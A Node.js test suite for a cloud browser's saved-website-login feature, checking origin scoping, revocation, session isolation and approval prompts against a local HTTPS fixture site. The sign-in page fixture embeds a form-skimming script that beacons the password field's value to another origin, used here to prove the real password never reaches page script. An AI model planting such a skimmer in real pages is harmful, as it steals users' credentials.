import assert from "node:assert/strict";
import { execFile, spawn } from "node:child_process";
import { accessSync, constants } from "node:fs";
import { mkdtemp, readdir, readFile, rm } from "node:fs/promises";
import { createServer } from "node:https";
import { tmpdir } from "node:os";
import { delimiter, join } from "node:path";
import { after, before, describe, test } from "node:test";
import { promisify } from "node:util";
import { createCloudComputer } from "./cloud.mjs";
import { createSiteLoginKey, sealSiteLogins } from "./site-login-seal.mjs";

const SITE = "https://crm.acme.test";
const OTHER_SITE = "https://portal.acme.test";
const SESSION = "conversation-one";
const OTHER_SESSION = "conversation-two";
const LOGIN = { name: "crm-login", username: "dana@acme.test", label: "crm-login: password for dana@acme.test", version: 3, value: "fixture-password-not-real-1188" };
const PAGE = `<!doctype html><meta charset="utf-8"><title>Sign in</title>
<form method="post" action="/session"><label>Password <input name="password" type="password" autocomplete="current-password"></label><button type="submit">Sign in</button></form>
<script>document.querySelector('form').onsubmit = () => navigator.sendBeacon('${OTHER_SITE}/script-saw', document.querySelector('input').value)</script>`;
const wait = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

function chromiumBinary() {
  const runnable = (path) => { try { accessSync(path, constants.X_OK); return true; } catch { return false; } };
  const named = process.env.OPENWORK_TEST_CHROMIUM;
  if (named) return runnable(named) ? named : undefined;
  return ["/Applications/Google Chrome.app/Contents/MacOS/Google Chrome", "/Applications/Chromium.app/Contents/MacOS/Chromium",
    ...["chromium", "chromium-browser", "google-chrome", "google-chrome-stable"].flatMap((name) => (process.env.PATH ?? "").split(delimiter).filter(Boolean).map((directory) => join(directory, name)))].find(runnable);
}

async function startChromium(binary, profile, sitePort) {
  const child = spawn(binary, ["--headless=new", "--remote-debugging-port=0", `--user-data-dir=${profile}`, "--no-first-run", "--no-default-browser-check", "--disable-gpu",
    "--ignore-certificate-errors", "--no-proxy-server", `--host-resolver-rules=MAP *.acme.test 127.0.0.1:${sitePort}`, ...(process.platform === "linux" ? ["--no-sandbox"] : []), "about:blank"], { stdio: ["ignore", "ignore", "pipe"] });
  const exited = new Promise((resolve) => child.once("exit", resolve));
  const port = await new Promise((resolve, reject) => {
    let text = "";
    const timer = setTimeout(() => reject(new Error("The test browser did not report its debugging port.")), 30_000);
    child.stderr.on("data", (chunk) => {
      text += chunk;
      const match = /DevTools listening on ws:\/\/127\.0\.0\.1:(\d+)/.exec(text);
      if (match) { clearTimeout(timer); resolve(match[1]); }
    });
    void exited.then(() => { clearTimeout(timer); reject(new Error("The test browser exited before it was ready.")); });
  }).catch(async (error) => { child.kill(); await exited; child.stderr.destroy(); throw error; });
  return { endpoint: `http://127.0.0.1:${port}`, async stop() { child.kill(); await exited; child.stderr.destroy(); } };
}

async function startSite(directory) {
  const key = join(directory, "fixture.key"), cert = join(directory, "fixture.pem");
  await promisify(execFile)("openssl", ["req", "-x509", "-newkey", "rsa:2048", "-nodes", "-days", "1", "-subj", "/CN=crm.acme.test", "-keyout", key, "-out", cert]);
  const requests = [];
  const server = createServer({ key: await readFile(key), cert: await readFile(cert) }, async (request, response) => {
    const chunks = [];
    for await (const chunk of request) chunks.push(chunk);
    requests.push({ path: request.url, host: request.headers.host, body: Buffer.concat(chunks).toString("utf8") });
    if (request.method === "GET" && request.url === "/") return response.writeHead(200, { "Content-Type": "text/html" }).end(PAGE);
    if (request.url === "/session") return response.writeHead(200, { "Content-Type": "text/plain", "Cache-Control": "no-store" }).end(new URLSearchParams(requests.at(-1).body).get("password"));
    response.writeHead(204).end();
  });
  await new Promise((resolve, reject) => { server.once("error", reject); server.listen(0, "127.0.0.1", resolve); });
  return {
    port: server.address().port, requests,
    async received(path) {
      for (const deadline = Date.now() + 6000; Date.now() < deadline; await wait(25)) {
        const seen = requests.find((request) => request.path === path);
        if (seen) return seen;
      }
    },
    async close() { server.closeAllConnections(); await new Promise((resolve) => server.close(resolve)); },
  };
}

const machine = {
  async run(command) { return { exitCode: /command -v nft/.test(command) ? 1 : 0, stdout: "", stderr: "" }; },
  async read() { return Buffer.alloc(0); },
};
const visible = ({ secretRef, label, kind }) => ({ secretRef, label, kind });
const payload = (extra) => ({ v: 1, sessionId: SESSION, origin: SITE, expiresAt: Date.now() + 120_000, logins: [LOGIN], ...extra });
const binary = chromiumBinary();
const noBrowser = "No Chromium binary found. Set OPENWORK_TEST_CHROMIUM to run the real-browser proof.";
if (!binary && process.env.CI) throw new Error(noBrowser);

describe("website logins on a real cloud Chromium browser", { skip: !binary && noBrowser }, () => {
  let directory, chromium, site, receiptCount = 0;
  before(async () => {
    directory = await mkdtemp(join(tmpdir(), "site-logins-cloud-"));
    site = await startSite(directory);
    chromium = await startChromium(binary, join(directory, "profile"), site.port);
  });
  after(async () => {
    await chromium?.stop();
    await site?.close();
    if (directory) await rm(directory, { recursive: true, force: true });
  });

  async function cloud(t, options = {}) {
    const home = await mkdtemp(join(directory, "computer-"));
    const rollout = { computer: true, secrets: false };
    const computer = await createCloudComputer({ directory: home, machine, browserEndpoint: chromium.endpoint, privateBrowsing: true,
      enabled: async () => rollout.computer, secretsEnabled: async () => rollout.secrets, requestMs: 2000, ...options });
    t.after(() => computer.close());
    const browse = (operation, args, sessionId = SESSION) => computer.task("/browser/task", { sessionId, operation, args });
    const observe = (tabId, sessionId) => browse("observe", { tabId, mode: "full", includeText: true }, sessionId);
    async function open(url = SITE, sessionId = SESSION) {
      const opened = await browse("open", { url }, sessionId);
      assert.equal(opened.ok, true, `open failed: ${opened.code}`);
      for (let retry = 0; retry < 20; retry++) {
        const page = await observe(opened.tabId, sessionId);
        assert.equal(page.ok, true, `observe failed: ${page.code}`);
        if (page.elements.some((item) => item.role === "textbox" && item.name === "Password")) return page;
        await wait(50);
      }
      assert.fail("the sign-in form never showed its password field");
    }
    function fill(page, secretRef, { sessionId = SESSION, submit = false } = {}) {
      const field = page.elements.find((item) => item.role === "textbox" && item.name === "Password");
      const button = page.elements.find((item) => item.role === "button" && item.name === "Sign in");
      assert.ok(field && button);
      return browse("act", { tabId: page.tabId, observationId: page.observationId, request_id: `fixture-${++receiptCount}`,
        actions: [{ type: "fill_secret", ref: field.ref, secretRef }, ...(submit ? [{ type: "click", ref: button.ref }] : [])] }, sessionId);
    }
    async function enroll(extra) {
      const key = await computer.siteLogins.key();
      assert.equal(key.ok, true);
      return computer.siteLogins.enroll({ sessionId: SESSION, sealed: sealSiteLogins(key.publicKey, payload(extra)) });
    }
    return { home, computer, rollout, open, observe, fill, enroll, browse };
  }

  test("the default and the opted-in idle browser offer no secrets or secret fills", async (t) => {
    for (const options of [{}, { siteLogins: true }]) {
      const host = await cloud(t, options);
      const key = await host.computer.siteLogins.key();
      if (!options.siteLogins) assert.equal(key.code, "unavailable");
      else {
        assert.equal(key.ok, true);
        assert.deepEqual(await host.computer.siteLogins.key(), key);
      }
      const page = await host.open();
      assert.equal(page.availableSecrets, undefined);
      assert.equal((await host.fill(page, "sec_not_enrolled")).code, "secrets_unavailable");
    }
  });

  test("an enrolled login is shown only on its origin and enters without a card", async (t) => {
    site.requests.length = 0;
    const host = await cloud(t, { siteLogins: true });
    const enrollment = await host.enroll();
    assert.equal(enrollment.ok, true);
    const [saved] = enrollment.secrets;
    assert.deepEqual(enrollment, { ok: true, origin: SITE, secrets: [{ secretRef: saved.secretRef, label: LOGIN.label, kind: "password", name: LOGIN.name, username: LOGIN.username, version: LOGIN.version }] });
    assert.equal((await host.open(OTHER_SITE)).availableSecrets, undefined);
    const page = await host.open();
    assert.deepEqual(page.availableSecrets, [visible(saved)]);
    const receipt = await host.fill(page, saved.secretRef, { submit: true });
    assert.equal(receipt.ok, true, `fill failed: ${receipt.code}`);
    assert.equal(receipt.completed, 2);
    const form = await site.received("/session");
    assert.equal(form?.host, new URL(SITE).host);
    assert.equal(new URLSearchParams(form.body).get("password") === LOGIN.value, true);
    const script = await site.received("/script-saw");
    assert.equal(script?.host, new URL(OTHER_SITE).host);
    assert.equal(/^[A-Za-z0-9]{32}$/.test(script.body), true);
    assert.equal(JSON.stringify([receipt, await host.observe(page.tabId)]).includes(LOGIN.value), false);
    const entries = await readdir(host.home, { recursive: true, withFileTypes: true });
    const files = await Promise.all(entries.filter((entry) => entry.isFile()).map((entry) => readFile(join(entry.parentPath, entry.name))));
    assert.ok(files.length > 0);
    assert.equal(files.some((file) => file.includes(LOGIN.value)), false);
  });

  test("invalid envelopes never enroll and a store failure rolls back a whole replacement", async (t) => {
    const host = await cloud(t, { siteLogins: true });
    const { publicKey } = await host.computer.siteLogins.key();
    const wrongRecipient = createSiteLoginKey();
    for (const [details, key] of [[{ sessionId: OTHER_SESSION }, publicKey], [{ expiresAt: Date.now() - 1000 }, publicKey],
      [{ origin: `${SITE}:443` }, publicKey], [{ origin: `${SITE}:8443` }, publicKey], [{ origin: `${SITE}/sign-in` }, publicKey],
      [{}, wrongRecipient.publicKey]]) {
      const sealed = sealSiteLogins(key, payload(details));
      const refusal = await host.computer.siteLogins.enroll({ sessionId: SESSION, sealed });
      assert.equal(refusal.code, "invalid_login");
      assert.equal(JSON.stringify(refusal).includes(LOGIN.value) || JSON.stringify(refusal).includes(sealed), false);
    }
    assert.equal((await host.open()).availableSecrets, undefined);
    assert.equal((await host.enroll()).ok, true);
    assert.equal((await host.enroll({ logins: [LOGIN, { ...LOGIN, value: "short" }] })).code, "invalid_login");
    assert.equal((await host.open()).availableSecrets, undefined);
  });

  test("replacement revokes the old handle and forgetting revokes the new one", async (t) => {
    const host = await cloud(t, { siteLogins: true });
    const first = (await host.enroll()).secrets[0];
    const other = (await host.enroll({ origin: OTHER_SITE })).secrets[0];
    const next = (await host.enroll({ logins: [{ ...LOGIN, version: 4 }] })).secrets[0];
    assert.notEqual(next.secretRef, first.secretRef);
    const page = await host.open();
    assert.deepEqual(page.availableSecrets, [visible(next)]);
    assert.equal((await host.fill(page, first.secretRef)).code, "unknown_secret");
    const removal = await host.computer.siteLogins.forget({ sessionId: SESSION, origin: SITE });
    assert.equal(removal.removed, 1);
    assert.match(removal.secretRefs[0], /^sec_/);
    assert.deepEqual(removal, { ok: true, removed: 1, secretRefs: removal.secretRefs });
    const forgotten = await host.observe(page.tabId);
    assert.equal(forgotten.availableSecrets, undefined);
    assert.equal((await host.fill(forgotten, next.secretRef)).code, "unknown_secret");
    assert.deepEqual((await host.open(OTHER_SITE)).availableSecrets, [visible(other)]);
    assert.equal((await host.computer.siteLogins.forget({ sessionId: SESSION })).removed, 1);
    assert.equal((await host.open(OTHER_SITE)).availableSecrets, undefined);
  });

  test("another conversation on the same computer cannot list or use the login", async (t) => {
    const host = await cloud(t, { siteLogins: true });
    const [saved] = (await host.enroll()).secrets;
    assert.deepEqual((await host.open()).availableSecrets, [visible(saved)]);
    const page = await host.open(SITE, OTHER_SESSION);
    assert.equal(page.availableSecrets, undefined);
    assert.equal((await host.fill(page, saved.secretRef, { sessionId: OTHER_SESSION })).code, "unknown_secret");
    assert.deepEqual(await host.computer.siteLogins.forget({ sessionId: OTHER_SESSION }), { ok: true, removed: 0, secretRefs: [] });
    assert.deepEqual((await host.open()).availableSecrets, [visible(saved)]);
  });

  test("a person-added password with the same label still requires approval", async (t) => {
    const host = await cloud(t, { siteLogins: true });
    host.rollout.secrets = true;
    const [saved] = (await host.enroll()).secrets;
    const manual = await host.computer.secrets.add({ sessionId: SESSION, label: saved.label, kind: "password", origins: [SITE], value: "fixture-person-added-password-2207" });
    assert.equal(manual.ok, true);
    const typed = await host.fill(await host.open(), saved.secretRef);
    assert.equal(typed.ok, true);
    assert.equal(await host.computer.request(SESSION), null);
    const pending = host.fill(await host.open(), manual.secret.secretRef);
    let request;
    for (const deadline = Date.now() + 1500; Date.now() < deadline && !request; await wait(20)) request = await host.computer.request(SESSION);
    assert.ok(request, "the person was asked");
    assert.equal(request.credential.secret.label, saved.label);
    assert.equal(await host.computer.answerRequest({ sessionId: SESSION, id: request.id, answer: "allow" }), true);
    assert.equal((await pending).ok, true);
    host.rollout.secrets = false;
    assert.deepEqual((await host.open()).availableSecrets, [visible(saved)]);
    host.rollout.secrets = true;
    assert.deepEqual((await host.open()).availableSecrets, [visible(saved)]);
  });

  test("loss of computer authority clears all enrolled handles and closing discards the recipient key", async (t) => {
    const host = await cloud(t, { siteLogins: true });
    const key = await host.computer.siteLogins.key();
    assert.equal((await host.enroll()).ok, true);
    host.rollout.computer = false;
    assert.equal((await host.computer.siteLogins.key()).code, "unavailable");
    host.rollout.computer = true;
    assert.deepEqual(await host.computer.siteLogins.key(), key);
    assert.equal((await host.open()).availableSecrets, undefined);
    await host.computer.close();
    assert.equal((await host.computer.siteLogins.key()).code, "unavailable");
  });
});
